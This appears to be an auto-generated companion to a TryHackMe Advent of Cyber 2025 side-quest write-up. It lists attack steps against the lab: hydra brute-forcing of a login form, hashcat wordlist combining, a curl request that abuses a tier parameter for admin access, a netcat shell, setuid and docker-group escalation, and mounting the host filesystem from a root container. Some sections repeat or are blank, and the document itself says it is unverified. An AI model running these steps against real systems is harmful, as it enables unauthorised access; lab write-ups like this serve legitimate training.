# The Great Disappearing Act

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AC1E18818ED66F63`
> Repository: Elyasuuuuu/write-up
> Original path: TryHackMe/The Great Disappearing Act.md
> Source: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/The%20Great%20Disappearing%20Act.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** TryHackMe
**Difficulty:** 

## Description

"Can you help Hopper escape his wrongful imprisonment in HopSec asylum?"* The first Advent of Cyber 2025 side quest — a multi-stage escape room blending social media OSINT, credential brute-forcing, JWT/API abuse, and Docker privilege escalation to free Hopper from HopSec Asylum. Objectives: Activate the side quest with the key from Day 17 Brute-force guard credentials and unlock Hopper's cell Bypass the Psych Ward keypad via the video portal API Escalate on the video-ops host and reach the SCADA terminal Submit all three flags to escape the facility Prerequisite: Side quest key from Advent of Cyber Day 17.

## Concept

"Can you help Hopper escape his wrongful imprisonment in HopSec asylum?"* The first Advent of Cyber 2025 side quest — a multi-stage escape room blending social media OSINT, credential brute-forcing, JWT/API abuse, and Docker privilege escalation to free Hopper from HopSec Asylum. Objectives: Activate the side quest with the key from Day 17 Brute-force guard credentials and unlock Hopper's cell Bypass the Psych Ward keypad via the video portal API Escalate on the video-ops host and reach the SCADA terminal Submit all three flags to escape the facility Prerequisite: Side quest key from Advent of Cyber Day 17.

## Objective

Reproduce the documented solution for The Great Disappearing Act and recover the flag.

## Prerequisites

- Side quest key from Advent of Cyber Day 17.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Activation — Port 21337
- Activation — Port 21337 (command 2)
- Wordlist combinator attack
- Wordlist combinator attack (command 2)

## Tools

nmap, curl, netcat, python, hashcat, hydra, docker

## Phases

### analysis: Activation — Port 21337

Deploy the machine and scan: Port 21337 hosts an activation page. Enter the side quest key obtained from the AoC Day 17 room to unlock the full challenge environment. Add to /etc/hosts:

```bash
nmap -sV -sC -p-
```

### analysis: Activation — Port 21337 (command 2)

Deploy the machine and scan: Port 21337 hosts an activation page. Enter the side quest key obtained from the AoC Day 17 room to unlock the full challenge environment. Add to /etc/hosts:

Documented artifact:
  hopsecasylum.com

### exploitation: Wordlist combinator attack

Build two wordlists — one with name/keyword variants, one with numbers and symbols (1982, 43, !, $, etc.) — then combine: Brute-force the login on port 8080 (not 80): Log in to the security console and unlock Cell / Storage to obtain Flag 1.

```bash
/opt/hashcat-utils/src/combinator.bin words.txt numbers.txt > combined.txt
```

### exploitation: Wordlist combinator attack (command 2)

Build two wordlists — one with name/keyword variants, one with numbers and symbols (1982, 43, !, $, etc.) — then combine: Brute-force the login on port 8080 (not 80): Log in to the security console and unlock Cell / Storage to obtain Flag 1.

```bash
hydra -s 8080 -t 16 -V -f \
  -l "guard.hopkins@hopsecasylum.com" \
  -P combined.txt  \
  http-post-form "/cgi-bin/login.sh:username=^USER^&password=<REDACTED_SECRET> username or password"
```

### exploitation: HPP exploit

The response grants an admin-tier ticket. Use it to access the admin camera manifest and watch the video feed — it shows someone entering a 6-digit keypad code. Submit that code on the Psych Ward door in the security console. You receive the first half of Flag 2.

```bash
curl -X POST "http://:13401/v1/streams/request?tier=admin" \
  -H "Authorization: Bearer " \
  -d '{"camera_id":"cam-admin","tier":"guard"}'
```

**Expected:** shows someone entering a 6-digit keypad code.

### exploitation: Stage 3 — Shell on Video-Ops Host (Port 13404)

Continue probing the video portal API. A POST endpoint returns a token when the correct parameters are supplied. Connect to port 13404 with netcat and paste the token: You land a shell as svc_vidops. In the home directory, read user_part2.txt for the second half of Flag 2. Combine both halves and submit the complete flag. Use the complete Flag 2 as the SCADA auth token when interacting with port 9001.

```bash
nc  13404
# paste token when prompted
```

**Expected:** returns a token when the correct parameters are supplied.

### privilege_escalation: Privilege escalation to dockermgr

On the video-ops host, a setuid binary grants access to the dockermgr user: Add yourself to the docker group:

```bash
/usr/local/bin/diag_shell
```

### privilege_escalation: Privilege escalation to dockermgr (command 2)

On the video-ops host, a setuid binary grants access to the dockermgr user: Add yourself to the docker group:

```bash
sg docker -c "/bin/bash"
```

### analysis: Inside the SCADA container

List containers and exec into the asylum gate control container: Read the Python source at /opt/scada/scada_terminal.py and locate the UNLOCK_CODE constant. Submit that code on the Asylum Exit SCADA Terminal in the security console (:8080) to obtain Flag 3.

```bash
docker ps
docker exec -it  /bin/bash
```

### analysis: Bonus — Hidden Invite Code

For the hidden door (Side Quest 0 — Hopper's Memories), mount the host filesystem from inside a root container: Search the web CGI scripts on the host: The escape_check.sh script contains the invite code variable.

```bash
sg docker -c "docker run --user root -v /:/host --rm -it  /bin/bash"
```

### analysis: Bonus — Hidden Invite Code (command 2)

For the hidden door (Side Quest 0 — Hopper's Memories), mount the host filesystem from inside a root container: Search the web CGI scripts on the host: The escape_check.sh script contains the invite code variable.

```bash
grep -rnw /host/var/lib/snapd/hostfs/var/www/html/cgi-bin -e "THM" -e "INVITE"
```

## Source

- Repository: `Elyasuuuuu/write-up`
- Path: `TryHackMe/The Great Disappearing Act.md`
- Commit: `601933df3314a85d7fd873102befe0d8d300a458`
- URL: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/The%20Great%20Disappearing%20Act.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
